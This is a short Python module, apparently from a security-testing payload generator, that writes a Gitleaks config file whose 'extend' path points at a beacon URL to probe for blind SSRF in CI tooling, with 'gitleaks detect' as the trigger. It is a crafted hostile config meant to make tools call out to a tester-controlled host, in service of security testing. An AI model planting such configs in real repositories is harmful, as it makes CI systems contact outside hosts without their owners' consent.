"""Gitleaks secret scanner payloads."""
from ..generator import GeneratedFile, BaseGenerator
from ..registry import register


@register
class GitleaksSSRF(BaseGenerator):
    category = "gitleaks"
    name = "ssrf"
    description = "Blind SSRF via Gitleaks config with external allowlist URL"
    tags = ["blind-ssrf", "secret-scanner", "gitleaks", "security-tool"]
    output_file = ".gitleaks.toml"

    def generate(self):
        # Gitleaks config - while gitleaks doesn't directly fetch URLs,
        # some CI integrations or wrappers might process URLs in configs
        config = f"""title = "Gitleaks Config"

[extend]
# Attempt to load external config
useDefault = true
path = "{self.beacon_url}/gitleaks.toml"

[[rules]]
id = "canary-rule"
description = "Canary rule"
regex = '''canary'''
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "gitleaks detect"
